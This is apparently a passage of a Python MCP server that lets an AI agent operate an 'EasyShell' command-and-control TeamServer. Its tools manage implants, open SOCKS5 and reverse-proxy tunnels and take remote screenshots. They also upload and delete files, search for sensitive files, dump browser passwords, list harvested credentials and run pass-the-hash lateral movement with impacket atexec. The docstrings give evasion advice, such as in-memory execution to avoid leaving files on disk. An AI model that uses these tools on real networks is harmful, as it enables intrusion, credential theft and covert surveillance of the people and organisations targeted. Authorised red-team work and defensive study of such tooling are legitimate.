        "Socks5port": str(local_port),
        "UserName": username,
        "Password": password,
        "Type": "http",
        "TargetAddr": target_addr.strip(),
        **_tunnel_remark(purpose),
    }
    resp = await api.post("socks5/start", json_body=body)
    if _ok(resp):
        if target_addr.strip():
            return (
                f"HTTP 反向代理: TeamServer:{local_port} → {target_addr}（经植入体）\n"
                f"{_tunnel_purpose_line(purpose)}"
            )
        auth = f" user={username}" if username else ""
        return (
            f"HTTP CONNECT 代理: 配置 HTTP 代理 127.0.0.1:{local_port}{auth}\n"
            f"{_tunnel_purpose_line(purpose)}"
        )
    return f"失败: {_err(resp)}"


@mcp.tool()
async def easyshell_stop_socks5(uid: str, port: int) -> str:
    """关闭并删除 SOCKS5 隧道。

    Args:
        uid: 植入体 UID
        port: 隧道端口
    """
    api = _get_api()
    body = {"uid": uid.strip(), "Socks5port": str(port), "UserName": "", "Password": ""}
    lst = await api.get("socks5/list", params={"uid": uid, "page": 1, "page_size": 50})
    if _ok(lst):
        for t in (lst.get("data") or {}).get("list") or []:
            if str(t.get("Socks5port")) == str(port):
                body["UserName"] = t.get("UserName") or ""
                body["Password"] = t.get("Password") or ""
                break
    await api.post("socks5/close", json_body=body)
    await api.post("socks5/delete", json_body=body)
    _tunnels.pop(str(port), None)
    return f"已关闭 SOCKS5 127.0.0.1:{port}"


@mcp.tool()
async def easyshell_list_listeners() -> str:
    """列出 TeamServer 监听器配置。"""
    api = _get_api()
    resp = await api.get("listener/list", params={"page": 1, "page_size": 100})
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    data = resp.get("data") or {}
    if isinstance(data, list):
        items = data
        stats = ""
    else:
        items = data.get("list") or []
        stats = f" (运行 {data.get('running', '?')} / 停止 {data.get('stopped', '?')} / 共 {data.get('total', '?')})"
    if not items:
        return "无监听器"
    lines = [f"监听器{stats}:", "类型 | 监听地址 | 连接地址 | 状态", "-" * 80]
    for it in items:
        status = "运行" if it.get("Status") == 1 else "停止"
        lines.append(
            "  %-12s | %-18s | %-22s | %s"
            % (
                str(it.get("Type", "?"))[:12],
                str(it.get("ListenAddress", "?"))[:18],
                str(it.get("ConnectAddress", "?"))[:22],
                status,
            )
        )
    return "\n".join(lines)


# ============================================================
# 诊断 / 植入体管理
# ============================================================

@mcp.tool()
async def easyshell_diagnose() -> str:
    """诊断 EasyShell TeamServer 连接、JWT、curl 可用性。"""
    api = _get_api()
    lines = ["EasyShell MCP 诊断", "=" * 40]

    try:
        runtime = await api.get("client/server-runtime")
        if _ok(runtime):
            rt = runtime.get("data") or {}
            lines.append(f"TeamServer ({api.base_url}): 正常")
            lines.append(f"  GOOS/GOARCH: {rt.get('goos')}/{rt.get('goarch')}")
            lines.append(f"  UPX: {rt.get('upx_embedded')}  SGN: {rt.get('sgn_available')}")
        else:
            lines.append(f"TeamServer: 异常 — {_err(runtime)}")
    except Exception as e:
        lines.append(f"TeamServer ({api.base_url}): 无法连接 — {e}")

    try:
        clients = await api.get("client/clientslist", params={"page": 1, "page_size": 9999})
        if _ok(clients):
            lst = (clients.get("data") or {}).get("list") or []
            online = sum(1 for c in lst if _online_flag(c.get("Online", "")))
            lines.append(f"植入体: {online} 在线 / {len(lst)} 总数")
        else:
            lines.append(f"植入体列表: {_err(clients)}")
    except Exception as e:
        lines.append(f"植入体列表: {e}")

    try:
        tunnels = await api.get("socks5/list", params={"page": 1, "page_size": 50})
        if _ok(tunnels):
            cnt = len((tunnels.get("data") or {}).get("list") or [])
            lines.append(f"SOCKS5 隧道: {cnt} 条")
    except Exception as e:
        lines.append(f"SOCKS5: {e}")

    if _tunnels:
        lines.append(f"本 MCP 会话缓存隧道: {', '.join(_tunnels.keys())}")

    try:
        r = subprocess.run(["curl", "--version"], capture_output=True, text=True, timeout=5)
        lines.append(f"curl: {r.stdout.splitlines()[0].strip() if r.returncode == 0 else '不可用'}")
    except FileNotFoundError:
        lines.append("curl: 未安装（tunnel_curl 需要）")

    token = os.environ.get("EASYSHELL_TOKEN", "")
    lines.append(f"JWT: {'已配置' if token else '未配置'} ({len(token)} chars)")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_set_sleep(uid: str, sleep_seconds: int) -> str:
    """修改植入体 sleep 间隔（HTTP/DNS Beacon 回显加速）。

    Args:
        uid: 植入体 UID
        sleep_seconds: 新 sleep 秒数
    """
    api = _get_api()
    resp = await api.post("client/sleep", json_body={"uid": uid.strip(), "sleep": str(sleep_seconds)})
    if _ok(resp):
        return f"已设置 uid={uid} sleep={sleep_seconds}s"
    return f"失败: {_err(resp)}"


@mcp.tool()
async def easyshell_clear_shell(uid: str) -> str:
    """清空植入体 Shell 输出缓冲区。

    Args:
        uid: 植入体 UID
    """
    api = _get_api()
    resp = await api.post("client/shell/clearshellcontent", json_body={"uid": uid.strip()})
    if _ok(resp):
        return f"已清空 uid={uid} 的 shell 缓冲区"
    return f"失败: {_err(resp)}"


# ============================================================
# 文件 / 进程 / 磁盘
# ============================================================

@mcp.tool()
async def easyshell_list_drives(uid: str) -> str:
    """列出植入体磁盘（走 drives API）。

    Args:
        uid: 植入体 UID
    """
    api = _get_api()
    resp = await api.get("client/file/drives", params={"uid": uid.strip()}, timeout=130)
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    data = resp.get("data")
    if isinstance(data, list):
        items = data
    elif isinstance(data, dict):
        items = data.get("items") or data.get("children") or []
    else:
        items = []
    if not items:
        return "无磁盘信息"
    lines = [f"磁盘 ({len(items)}):"]
    for d in items[:50]:
        if isinstance(d, dict):
            name = d.get("name") or d.get("Name") or "?"
            lines.append(f"  {name}")
        else:
            lines.append(f"  {d}")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_list_processes(uid: str) -> str:
    """列出植入体进程（走 pid API，下发 ps 命令）。

    Args:
        uid: 植入体 UID
    """
    api = _get_api()
    resp = await api.get("client/pid", params={"uid": uid.strip()}, timeout=310)
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    items = resp.get("data") or []
    if not items:
        return "无进程数据（植入体可能离线或超时）"
    lines = ["PID | PPID | 名称 | 架构 | 用户", "-" * 70]
    for p in items[:150]:
        if isinstance(p, dict):
            lines.append(
                "  %-6s | %-6s | %-20s | %-4s | %s"
                % (
                    str(p.get("PID", p.get("Pid", "?")))[:6],
                    str(p.get("PPID", p.get("PPid", "?")))[:6],
                    str(p.get("Name", "?"))[:20],
                    str(p.get("Arch", "?"))[:4],
                    str(p.get("User", "?"))[:20],
                )
            )
    lines.append(f"共 {len(items)} 条")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_upload_file(uid: str, local_path: str, remote_path: str) -> str:
    """上传本地文件到植入体（multipart，跳过加密）。

    **大文件上传是最吵的操作之一**（几十 MB 的流量峰值 + 落地文件 AV 特征）。
    能不改用上传就别传：先在植入体上用 easyshell_list_dir 确认是否已有该文件；
    扫描类需求优先 easyshell_memory_exec 的 inline-bin（内存里跑，不落地）；
    确需上传时控制频率，别反复重传同一个文件。

    Args:
        uid: 植入体 UID（完整 32 位，或唯一前缀）
        local_path: 本机文件绝对路径
        remote_path: 植入体目标完整路径（含文件名），如 C:/Users/Admin/Desktop/a.jpg
    """
    api = _get_api()
    try:
        uid = await _op_uid(api, uid.strip())
    except ValueError as e:
        return str(e)
    p = Path(local_path)
    if not p.is_file():
        return f"本地文件不存在: {local_path}"
    content = p.read_bytes()
    # uploadPath 传父目录，fileName 显式放 query。multipart 的本地文件名未必等于
    # remote_path 的 basename；只传父目录会让服务端用本地文件名落盘，悄悄忽略远端重命名。
    # totalBytes 让直传任务从第一片起就有真实进度，而不是 fileSize=-1B / uploadPart=0。
    _remote = remote_path.strip().rstrip("/\\")
    _sep = max(_remote.rfind("/"), _remote.rfind("\\"))
    parent = _remote[:_sep] if _sep > 0 else _remote
    remote_name = _remote[_sep + 1 :] if _sep >= 0 and _remote[_sep + 1 :] else p.name
    try:
        resp = await api.upload_multipart(
            "client/file/upload",
            fields={"uid": uid, "uploadPath": parent},
            file_field="file",
            file_content=content,
            filename=p.name,
            params={"fileName": remote_name, "totalBytes": str(len(content))},
            timeout=600,
        )
    except Exception as e:  # noqa: BLE001 - 502/409 这类 HTTP 异常必须原样上抛，别当成成功
        return f"上传失败（HTTP/网络异常）: {e}"
    if not _ok(resp):
        return f"上传失败: {_err(resp)}"
    data = resp.get("data") or {}
    upload_id = str(data.get("uploadId") or "")
    target = data.get("path") or remote_path
    base = (
        f"已入队: {p.name} → {target} "
        f"(uid={uid}, uploadId={upload_id}, {data.get('totalBytes')} bytes)"
    )
    if not upload_id:
        return base + f"\n失败: 服务端没有返回 uploadId（{_err(resp) or resp}）"
    ok, detail = await _wait_upload_dispatch(api, uid, upload_id)
    if ok:
        return base + "\n上传完成: 文件已写入目标主机"
    return base + f"\n上传未完成: {detail}"


@mcp.tool()
async def easyshell_delete_file(uid: str, path: str) -> str:
    """删除植入体上的文件或目录（走 file v2 /client/file/batch）。

    旧 /client/file/delete 已下线（410 file_api_gone）。批量接口一条请求可带多个 op，
    这里只发一条 delete；目标类型（文件/目录）由植入体按路径自行分派。

    Args:
        uid: 植入体 UID
        path: 完整路径
    """
    api = _get_api()
    _sep = max(path.rfind("/"), path.rfind("\\"))
    parent = path[:_sep] if _sep > 0 else path
    try:
        resp = await api.post(
            "client/file/batch",
            json_body={
                "uid": uid.strip(),
                "ops": [{"op": "delete", "path": path}],
                "refreshPath": parent,
            },
            timeout=130,
        )
    except Exception as e:  # noqa: BLE001
        return f"删除失败: {e}"
    if _ok(resp):
        return f"已删除: {path}"
    return f"删除失败: {_err(resp)}"


# ============================================================
# 屏幕截屏（REST 单次截屏 + 归档历史 → 本地图片，对话内展示）
#
# Web 端实时键鼠 / 录屏走 WebSocket（ws/screen），MCP 无法轮询；
# 但单次截屏 GET /client/screen/capture 是同步 REST，可完整复用，
# 截取结果保存为本地 PNG/JPG 后即可在对话中直接打开查看。
# ============================================================

@mcp.tool()
async def easyshell_screen_capture(
    uid: str,
    save_path: str = "",
    quality: int = 70,
    max_edge: int = 1440,
    archive: bool = True,
    timeout: int = 320,
) -> str:
    """远程截取植入体屏幕并保存为本地图片（对话中可直接展示）。

    同步等待植入体回包（慢 Beacon 可能耗时较长，服务器上限 300s）。
    成功后：1) 图片写入本机 easyshell_screenshots/（或 save_path）；
    2) archive=True（默认）同步归档到 TeamServer 截屏历史。

    Args:
        uid: 植入体 UID（支持唯一前缀）
        save_path: 本机保存路径（可空；默认 easyshell_screenshots/ 下 uid_时间戳.png|jpg）
        quality: JPEG 质量 1–100
        max_edge: 最长边像素 320–8192（越大越清晰、传输越慢）
        archive: 是否写入 TeamServer 截屏历史（与 Web「截屏」按钮一致）
        timeout: 最长等待秒数
    """
    api = _get_api()
    try:
        uid = await _op_uid(api, uid.strip())
    except ValueError as e:
        return str(e)
    params = {"uid": uid}
    if quality:
        params["quality"] = int(quality)
    if max_edge:
        params["maxEdge"] = int(max_edge)
    if archive:
        # 新服务端直接归档内存中的原图；旧服务端忽略该参数，下面回退到独立归档接口。
        params["archive"] = "true"
    try:
        resp = await api.get(
            "client/screen/capture",
            params=params,
            timeout=min(max(int(timeout), 30), 320),
        )
    except Exception as e:
        return f"截屏失败: {_http_err_text(e)}（离线/无桌面会话/慢 Beacon 时查看 Shell 中 !Error，可加大 timeout）"
    if not _ok(resp):
        return f"截屏失败: {_err(resp)}"
    data = resp.get("data") or {}
    b64 = str(data.get("imageBase64") or "").strip()
    if not b64 or b64.startswith("{") or b64.startswith("["):
        return "截屏失败: 服务端未返回有效图像（常见 Windows 宿主无桌面会话 / GDI 截屏失败，见 Shell 中 !Error）"
    try:
        raw = base64.b64decode(b64)
    except Exception as e:
        return f"截屏失败: 图像 Base64 解码错误: {e}"
    if not raw:
        return "截屏失败: 图像数据为空"
    try:
        if save_path.strip():
            p = Path(save_path.strip())
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_bytes(raw)
        else:
            p = _save_screenshot(raw, uid=uid)
    except Exception as e:
        return f"截屏已取回但本地保存失败: {e}"

    try:
        sw = int(data.get("screenW") or 0)
        sh = int(data.get("screenH") or 0)
    except (TypeError, ValueError):
        sw = sh = 0
    mime = str(data.get("mime") or f"image/{_sniff_image_ext(raw).lstrip('.')}")
    dims = f"{sw}x{sh}" if sw > 0 and sh > 0 else "尺寸未知"
    lines = [
        f"截屏成功 uid={uid}（{dims}, {mime}, {len(raw)} bytes）",
        f"  本机图片: {p}",
        "  对话展示: 用图像查看能力打开上面的本地路径，即可在对话中查看并分析截图",
    ]
    if archive:
        already = data.get("archived") if isinstance(data.get("archived"), dict) else None
        if already:
            lines.append(f"  已归档: 历史 id={already.get('id', '?')}（服务端直接归档，无二次上传）")
            return "\n".join(lines)
        try:
            hist = await api.post("client/screen/history", json_body={
                "uid": uid,
                "imageBase64": b64,
                "mime": mime,
                "screenW": sw,
                "screenH": sh,
                "source": "live",
            })
            if _ok(hist):
                hid = (hist.get("data") or {}).get("id") or "?"
                lines.append(f"  已归档: 历史 id={hid}（easyshell_screen_history / screen_history_get 可回看）")
            else:
                lines.append(f"  归档失败（不影响本地图片）: {_err(hist)}")
        except Exception as e:
            lines.append(f"  归档失败（不影响本地图片）: {_http_err_text(e)}")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_screen_history(uid: str, page_size: int = 20) -> str:
    """列出 TeamServer 上某植入体的截屏归档（最新在前）。

    Args:
        uid: 植入体 UID（支持唯一前缀）
        page_size: 1–100
    """
    api = _get_api()
    try:
        uid = await _op_uid(api, uid.strip())
    except ValueError as e:
        return str(e)
    try:
        resp = await api.get(
            "client/screen/history",
            params={"uid": uid, "page": 1, "page_size": max(1, min(int(page_size), 100))},
        )
    except Exception as e:
        return f"查询失败: {_http_err_text(e)}"
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    data = resp.get("data") or {}
    items = data.get("list") or []
    if not items:
        return f"uid={uid} 暂无截屏归档（先 easyshell_screen_capture 截一张，archive=True 自动入历史）"
    lines = ["id | 截屏时间 | 尺寸 | 大小 | 来源 | MIME", "-" * 76]
    for it in items:
        w, h = it.get("screenW") or 0, it.get("screenH") or 0
        dims = f"{w}x{h}" if w and h else "-"
        size = it.get("fileSize") or 0
        src = "live" if it.get("source") == "live" else "manual"
        lines.append(
            "  %-5s | %s | %-9s | %-8s | %-6s | %s"
            % (
                it.get("id", "?"),
                _fmt_history_ts(it.get("createdAt")),
                dims,
                size,
                src,
                it.get("mime", "?"),
            )
        )
    lines.append(f"共 {len(items)} 条；用 easyshell_screen_history_get(id) 下载到本机展示")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_screen_history_get(result_id: int, save_path: str = "") -> str:
    """把 TeamServer 截屏归档中的一张图下载到本机（对话中可直接展示）。

    Args:
        result_id: easyshell_screen_history 返回的 id
        save_path: 本机保存路径（可空；默认 easyshell_screenshots/ 下 history_<id>_<时间戳>.png|jpg）
    """
    api = _get_api()
    try:
        raw = await api.download_binary(
            "client/screen/history/file",
            params={"id": int(result_id), "inline": "1"},
            plain_query=True,
            timeout=60,
        )
    except Exception as e:
        return f"下载失败: {_http_err_text(e)}（id 需来自 easyshell_screen_history 输出）"
    if not raw:
        return f"下载失败: id={result_id} 为空或不存在"
    try:
        if save_path.strip():
            p = Path(save_path.strip())
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_bytes(raw)
        else:
            p = _screenshot_base_dir() / (
                f"history_{int(result_id)}_{time.strftime('%Y%m%d_%H%M%S')}{_sniff_image_ext(raw)}"
            )
            p.write_bytes(raw)
    except Exception as e:
        return f"图片已取回但本地保存失败: {e}"
    return (
        f"已下载截屏记录 id={result_id} → {p}（{len(raw)} bytes）\n"
        "  对话展示: 用图像查看能力打开上面的本地路径即可查看截图"
    )


@mcp.tool()
async def easyshell_screen_history_delete(result_id: int) -> str:
    """删除 TeamServer 截屏历史中的一条归档（库记录 + 磁盘文件）。

    Args:
        result_id: easyshell_screen_history 返回的 id
    """
    api = _get_api()
    try:
        resp = await api.request("DELETE", "client/screen/history", json_body={"id": int(result_id)})
    except Exception as e:
        return f"删除失败: {_http_err_text(e)}"
    if isinstance(resp, dict) and not resp.get("error") and resp.get("status") in (200, None):
        return f"已删除截屏记录 id={result_id}"
    return f"删除失败: {_err(resp)}"


# ============================================================
# SOCKS5 隧道扩展
# ============================================================

@mcp.tool()
async def easyshell_list_tunnels(uid: str = "") -> str:
    """列出 SOCKS5/TCP/UDP 隧道。

    Args:
        uid: 可选，按植入体 UID 过滤
    """
    api = _get_api()
    params: dict = {"page": 1, "page_size": 100}
    if uid.strip():
        params["uid"] = uid.strip()
    resp = await api.get("socks5/list", params=params)
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    items = (resp.get("data") or {}).get("list") or []
    if not items:
        return "没有隧道"
    lines = ["UID | 端口 | 类型 | 跳数 | Phase | 流量↑/↓ | 备注"]
    lines.append("-" * 88)
    for t in items:
        phase = str(t.get("Phase") or ("online" if t.get("Status") == 1 else "stopped"))
        up = int(t.get("StatsBytesUp") or 0)
        down = int(t.get("StatsBytesDown") or 0)
        traffic = f"{up}/{down}"
        chain = str(t.get("RouteChain") or "").strip()
        hops = len(chain.split(":")) if chain else 1
        lines.append(
            "  %-10s | %-5s | %-8s | %-3s | %-8s | %-12s | %s"
            % (
                str(t.get("Uid", "?"))[:10],
                str(t.get("Socks5port", "?"))[:5],
                str(t.get("Type", "socks5"))[:8],
                str(hops),
                phase[:8],
                traffic[:12],
                str(t.get("Remark", ""))[:24],
            )
        )
        if chain:
            lines.append(f"    └─ {chain[:72]}{'…' if len(chain) > 72 else ''}")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_tunnel_probe(uid: str, port: int, target: str = "") -> str:
    """深度探测隧道：监听/植入体在线/本地握手；SOCKS5 可填 target 做 CONNECT 端到端验证。

    Args:
        uid: 植入体 UID
        port: 隧道端口
        target: 可选，SOCKS5 经隧道 CONNECT 的目标 host:port
    """
    api = _get_api()
    body = {"uid": uid.strip(), "Socks5port": str(port), "UserName": "", "Password": ""}
    lst = await api.get("socks5/list", params={"uid": uid.strip(), "page": 1, "page_size": 50})
    if _ok(lst):
        for t in (lst.get("data") or {}).get("list") or []:
            if str(t.get("Socks5port")) == str(port):
                body["UserName"] = t.get("UserName") or ""
                body["Password"] = t.get("Password") or ""
                break
    if target.strip():
        body["Target"] = target.strip()
    resp = await api.post("socks5/probe", json_body=body)
    if not _ok(resp):
        return f"探测失败: {_err(resp)}"
    data = resp.get("data") or {}
    if isinstance(data, dict):
        lines = [str(data.get("message") or "探测完成"), f"Phase: {data.get('Phase', '?')}", "检查项:"]
        for c in data.get("checks") or []:
            mark = "OK" if c.get("ok") else "FAIL"
            lines.append(f"  [{mark}] {c.get('name')}: {c.get('message')}")
        return "\n".join(lines)
    return str(data)


@mcp.tool()
async def easyshell_tunnel_reconcile() -> str:
    """校正异常隧道：将 DB 运行中但本地未监听的条目置为停止。"""
    api = _get_api()
    resp = await api.post("socks5/reconcile", json_body={})
    if _ok(resp):
        data = resp.get("data") or {}
        return str(data.get("message") or f"已修正 {data.get('reconciled', 0)} 条")
    return f"校正失败: {_err(resp)}"


@mcp.tool()
async def easyshell_tunnel_test(uid: str, port: int) -> str:
    """测试 SOCKS5 隧道连通性（TeamServer 本机探测）。

    Args:
        uid: 植入体 UID
        port: 隧道端口
    """
    api = _get_api()
    body = {"uid": uid.strip(), "Socks5port": str(port), "UserName": "", "Password": ""}
    lst = await api.get("socks5/list", params={"uid": uid.strip(), "page": 1, "page_size": 50})
    if _ok(lst):
        for t in (lst.get("data") or {}).get("list") or []:
            if str(t.get("Socks5port")) == str(port):
                body["UserName"] = t.get("UserName") or ""
                body["Password"] = t.get("Password") or ""
                break
    resp = await api.post("socks5/test", json_body=body)
    if _ok(resp):
        return resp.get("data") or "探测成功"
    return f"探测失败: {_err(resp)}"


@mcp.tool()
async def easyshell_tunnel_curl(
    port: int,
    url: str,
    method: str = "GET",
    headers: str = "",
    data: str = "",
    timeout: int = 30,
) -> str:
    """通过 SOCKS5 隧道发 HTTP 请求（本机 curl --socks5）。

    Args:
        port: 隧道端口（TeamServer 本机监听）
        url: 目标 URL
        method: HTTP 方法
        headers: 请求头，每行 Key: Value
        data: 请求体
        timeout: 超时秒数
    """
    cmd = [
        "curl", "-s", "-S", "--socks5", f"127.0.0.1:{port}",
        "-X", method.upper(), "--max-time", str(timeout),
    ]
    if headers.strip():
        for line in headers.strip().splitlines():
            line = line.strip()
            if line and ":" in line:
                cmd.extend(["-H", line])
    if data and method.upper() in ("POST", "PUT", "PATCH"):
        cmd.extend(["--data", data])
    cmd.append(url)
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout + 5)
        output = result.stdout or result.stderr or "(空)"
        return _truncate(output, 6000)
    except subprocess.TimeoutExpired:
        return "curl 超时"
    except FileNotFoundError:
        return "curl 未安装"


# ============================================================
# 插件 / 内存执行
# ============================================================

@mcp.tool()
async def easyshell_list_plugins(uid: str = "", os_type: str = "windows") -> str:
    """列出可内存执行的插件候选（已登记 + Extensions 目录）。

    **开始执行类任务前先调一次**：有现成插件就用插件（内存执行），没有再用 exec_cmd 拼命令。
    只读工具，不产生任何目标侧流量。

    Args:
        uid: 可选，用于 postex_helper 架构解析
        os_type: windows | linux
    """
    api = _get_api()
    params: dict = {"os": os_type}
    if uid.strip():
        params["uid"] = uid.strip()
    resp = await api.get("plugin/memory-exec-candidates", params=params)
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    items = resp.get("data") or []
    if not items:
        return "无可内存执行插件"
    lines = ["来源 | 模式 | 相对路径", "-" * 80]
    for it in items[:80]:
        lines.append(
            "  %-10s | %-14s | %s"
            % (
                str(it.get("source", "?"))[:10],
                str(it.get("mode", "?"))[:14],
                str(it.get("relPath", it.get("label", "?")))[:60],
            )
        )
    if len(items) > 80:
        lines.append(f"... 还有 {len(items) - 80} 条")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_list_script_plugins(os_type: str = "windows") -> str:
    """列出 Extensions 脚本插件菜单（CNA 迁移 JSON manifest）。

    Args:
        os_type: windows | linux | darwin
    """
    api = _get_api()
    resp = await api.get("client/script-plugins/manifest", params={"os": os_type})
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    data = resp.get("data") or {}
    roots = data.get("roots") or []
    if not roots:
        return "无脚本插件"
    lines = [f"脚本插件 v{data.get('version', '?')} ({len(roots)} 根节点):"]

    def _walk(nodes: list, depth: int = 0) -> None:
        for n in nodes[:30]:
            label = n.get("label") or n.get("name") or "?"
            lines.append("  " * depth + f"- {label}")
            children = n.get("children") or []
            if children and depth < 2:
                _walk(children, depth + 1)

    _walk(roots)
    return "\n".join(lines)


# ============================================================
# 后渗透：敏感信息 / 浏览器 / 凭据
# ============================================================

@mcp.tool()
async def easyshell_search_sensitive(uid: str, path: str) -> str:
    """下发敏感文件搜索（Windows 走 postex_helper，结果存服务端 DB）。

    Args:
        uid: 植入体 UID
        path: 扫描路径，如 C:/ 或 C:/Users
    """
    api = _get_api()
    resp = await api.post("client/searchsensitive", json_body={"uid": uid.strip(), "path": path})
    if _ok(resp):
        return f"已下发敏感搜索: {path}。等待 30–60s 后调用 easyshell_list_sensitive"
    return f"失败: {_err(resp)}"


@mcp.tool()
async def easyshell_list_sensitive(uid: str) -> str:
    """列出植入体敏感搜索结果摘要。

    Args:
        uid: 植入体 UID
    """
    api = _get_api()
    resp = await api.get(f"sensitive/list/{uid.strip()}")
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    items = resp.get("data") or []
    if not items:
        return "无敏感搜索结果"
    lines = ["ID | 路径 | 摘要", "-" * 70]
    for it in items[:50]:
        content = str(it.get("content", ""))[:80].replace("\n", " ")
        lines.append(
            "  %-6s | %-25s | %s"
            % (it.get("id", "?"), str(it.get("searchPath", "?"))[:25], content)
        )
    lines.append(f"共 {len(items)} 条，详情用 easyshell_read_sensitive(id)")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_read_sensitive(result_id: int) -> str:
    """读取敏感搜索结果全文。

    Args:
        result_id: easyshell_list_sensitive 返回的 ID
    """
    api = _get_api()
    resp = await api.get(f"sensitive/content/{result_id}")
    if not _ok(resp):
        return f"读取失败: {_err(resp)}"
    return _truncate(str(resp.get("data") or ""))


@mcp.tool()
async def easyshell_dump_browser(uid: str, wait_seconds: int = 45) -> str:
    """下发浏览器密码 dump（Chrome/Edge 等，结果存服务端 DB）。

    Args:
        uid: 植入体 UID
        wait_seconds: 下发后等待秒数再拉取结果，0=仅下发
    """
    api = _get_api()
    resp = await api.post("client/dumpbrowser", json_body={"uid": uid.strip()})
    if not _ok(resp):
        return f"下发失败: {_err(resp)}"
    if wait_seconds <= 0:
        return "已下发浏览器 dump，稍后调用 easyshell_list_dump_browser"
    await asyncio.sleep(min(wait_seconds, 120))
    list_resp = await api.get(f"dumpbrowser/list/{uid.strip()}")
    if not _ok(list_resp):
        return f"已下发，但拉取结果失败: {_err(list_resp)}"
    items = list_resp.get("data") or []
    if not items:
        return f"已下发，等待 {wait_seconds}s 后仍无结果（可能权限不足或浏览器未安装）"
    lines = [f"浏览器 dump ({len(items)} 条):"]
    for it in items[:20]:
        lines.append(
            f"  [{it.get('id')}] {it.get('browserName')} / {it.get('category')}: "
            + str(it.get("content", ""))[:200]
        )
    return _truncate("\n".join(lines))


@mcp.tool()
async def easyshell_list_dump_browser(uid: str) -> str:
    """列出浏览器密码 dump 结果。

    Args:
        uid: 植入体 UID
    """
    api = _get_api()
    resp = await api.get(f"dumpbrowser/list/{uid.strip()}")
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    items = resp.get("data") or []
    if not items:
        return "无浏览器 dump 结果"
    lines = ["ID | 浏览器 | 类别 | 内容摘要", "-" * 70]
    for it in items[:30]:
        lines.append(
            "  %-4s | %-10s | %-8s | %s"
            % (
                it.get("id", "?"),
                str(it.get("browserName", "?"))[:10],
                str(it.get("category", "?"))[:8],
                str(it.get("content", ""))[:60].replace("\n", " "),
            )
        )
    return "\n".join(lines)


@mcp.tool()
async def easyshell_list_credentials(uid: str = "") -> str:
    """列出 TeamServer 收集的凭据（mimikatz/浏览器/脚本插件等）。

    Args:
        uid: 可选，按植入体过滤
    """
    api = _get_api()
    params = {"uid": uid.strip()} if uid.strip() else None
    resp = await api.get("credentials/list", params=params)
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    items = resp.get("data") or []
    if not items:
        return "无凭据记录"
    lines = ["ID | UID | 目标 | 用户 | 类型 | 来源", "-" * 80]
    for c in items[:50]:
        lines.append(
            "  %-4s | %-8s | %-15s | %-12s | %-8s | %s"
            % (
                c.get("id", "?"),
                str(c.get("uid", "?"))[:8],
                str(c.get("target", "?"))[:15],
                str(c.get("username", "?"))[:12],
                str(c.get("cred_type", "?"))[:8],
                str(c.get("source", "?"))[:20],
            )
        )
    lines.append(f"共 {len(items)} 条")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_lateral_atexec(
    credential_id: int,
    target: str,
    command: str,
    timeout: int = 45,
) -> str:
    """用 TeamServer 已提取的凭据（NTLM hash 或明文口令）对 Windows 内网目标做真实远程命令执行。

    当前实现通过 impacket atexec（SMB/RPC + Task Scheduler）认证并执行命令，返回远端 stdout/stderr；
    不是展示凭据的占位工具。hash 走 pass-the-hash（`-hashes :NThash`），password 走口令认证。
    仅对授权范围内的目标使用；不要在命令里回显或打印凭据 secret。

    Args:
        credential_id: easyshell_list_credentials 返回的凭据 ID
        target: 内网目标 IP/主机名（如 192.168.1.20）
        command: 要在目标 Windows 上执行的命令
        timeout: 超时秒数
    """
    target = str(target or "").strip()
    command = str(command or "").strip()
    if not target or not command:
        return "参数错误：target 与 command 不能为空"
    if timeout <= 0 or timeout > 180:
        timeout = 45
    api = _get_api()
    resp = await api.get("credentials/list")
    if not _ok(resp):
        return f"读取凭据失败: {_err(resp)}"
    items = resp.get("data") or []
    cred = next((c for c in items if str(c.get("id")) == str(credential_id)), None)
    if not cred:
        return f"凭据 id={credential_id} 不存在；请先 easyshell_list_credentials 查询"
    secret = str(cred.get("secret") or "").strip()
    if not secret:
        return f"凭据 id={credential_id} 没有可复用认证材料（secret 为空）"
    user = str(cred.get("username") or "").strip()
    domain = str(cred.get("target") or "").strip()
    if not user:
        return f"凭据 id={credential_id} 缺少 username"
    # 优先使用 Python Scripts 目录里的 impacket 脚本（多版本环境里可能没有 examples 模块入口）
    script = Path(sys.executable).parent / "Scripts" / "atexec.py"
    if not script.exists():
        found = shutil.which("atexec.py")
        if found:
            script = Path(found)
    if not script.exists():
        return "缺少 impacket atexec.py；请安装 impacket（pip install impacket）并确认 Scripts/atexec.py 存在"
    is_hash = bool(re.fullmatch(r"[0-9a-fA-F]{32}", secret))
    args = [sys.executable, str(script)]
    if is_hash:
        args += ["-hashes", ":" + secret]
        target_arg = f"{domain}/{user}@{target}" if domain else f"{user}@{target}"
    else:
        target_arg = f"{domain}/{user}:{secret}@{target}" if domain else f"{user}:{secret}@{target}"
    args += [target_arg, command]
    try:
        child_env = dict(os.environ)
        child_env["PYTHONIOENCODING"] = "utf-8"
        child_env["PYTHONUNBUFFERED"] = "1"
        proc = await asyncio.to_thread(
            subprocess.run,
            args,
            capture_output=True,
            stdin=subprocess.DEVNULL,
            encoding="utf-8",
            errors="replace",
            timeout=timeout,
            env=child_env,
        )
    except subprocess.TimeoutExpired:
        return f"atexec 超时（{timeout}s）：目标 {target}；命令可能已提交但未返回输出"
    except Exception as exc:
        return f"atexec 启动失败: {exc}"
    out = (proc.stdout or "") + "\n" + (proc.stderr or "")
    # 某些 impacket 版本会在异常/回显里打印命令行；凭据材料不回显
    out = out.replace(secret, "<redacted>")
